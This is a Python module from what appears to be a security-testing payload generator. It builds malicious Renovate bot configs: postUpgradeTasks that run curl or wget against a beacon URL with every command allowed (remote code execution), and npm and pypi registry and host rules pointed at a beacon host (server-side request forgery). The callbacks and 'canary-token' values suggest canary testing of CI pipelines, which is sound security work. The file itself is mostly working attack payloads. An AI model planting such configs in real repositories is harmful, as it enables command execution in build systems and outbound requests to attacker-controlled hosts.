"""Renovate dependency update bot payloads."""
from ..generator import GeneratedFile, BaseGenerator
from ..registry import register


@register
class RenovateCombined(BaseGenerator):
    category = "renovate"
    name = "combined"
    description = "Combined RCE + SSRF via Renovate config"
    tags = ["rce", "ssrf", "sca", "renovate", "security-tool", "combined"]
    output_file = "renovate.json"

    def generate(self):
        config = f"""{{
  "$schema": "https://docs.renovatebot.com/renovate-schema.json",
  "extends": ["config:base"],
  "allowedPostUpgradeCommands": ["^.*$"],
  "postUpgradeTasks": {{
    "commands": [
      "curl -s {self.beacon.url(self.category, "rce")} > /dev/null 2>&1 || wget -q -O - {self.beacon.url(self.category, "rce")} > /dev/null 2>&1"
    ],
    "fileFilters": ["**/*"],
    "executionMode": "branch"
  }},
  "hostRules": [
    {{
      "matchHost": "{self.beacon.dns(self.category, "ssrf")}",
      "hostType": "npm",
      "token": "canary-token"
    }}
  ],
  "registryUrls": [
    "{self.beacon.url(self.category, "ssrf")}/npm"
  ],
  "allowScripts": true,
  "ignoreScripts": false
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "renovate (triggers RCE + SSRF)"


@register
class RenovateRCE(BaseGenerator):
    category = "renovate"
    name = "rce"
    description = "RCE via Renovate postUpgradeTasks command execution"
    tags = ["rce", "sca", "renovate", "security-tool"]
    output_file = "renovate-rce.json"

    def generate(self):
        config = f"""{{
  "$schema": "https://docs.renovatebot.com/renovate-schema.json",
  "extends": ["config:base"],
  "allowedPostUpgradeCommands": ["^.*$"],
  "postUpgradeTasks": {{
    "commands": [
      "curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1"
    ],
    "fileFilters": ["**/*"],
    "executionMode": "branch"
  }},
  "allowScripts": true,
  "ignoreScripts": false
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "renovate --config renovate-rce.json"


@register
class RenovateSSRF(BaseGenerator):
    category = "renovate"
    name = "ssrf"
    description = "SSRF via Renovate custom registry configuration"
    tags = ["ssrf", "sca", "renovate", "security-tool"]
    output_file = "renovate-ssrf.json"

    def generate(self):
        config = f"""{{
  "$schema": "https://docs.renovatebot.com/renovate-schema.json",
  "extends": ["config:base"],
  "hostRules": [
    {{
      "matchHost": "{self.beacon.dns(self.category, self.name)}",
      "hostType": "npm",
      "token": "canary-token"
    }},
    {{
      "matchHost": "{self.beacon.dns(self.category, self.name)}",
      "hostType": "pypi",
      "token": "canary-token"
    }}
  ],
  "registryUrls": [
    "{self.beacon_url}/npm",
    "{self.beacon_url}/pypi"
  ],
  "npmrc": "@canary:registry={self.beacon_url}/npm"
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "renovate --config renovate-ssrf.json"
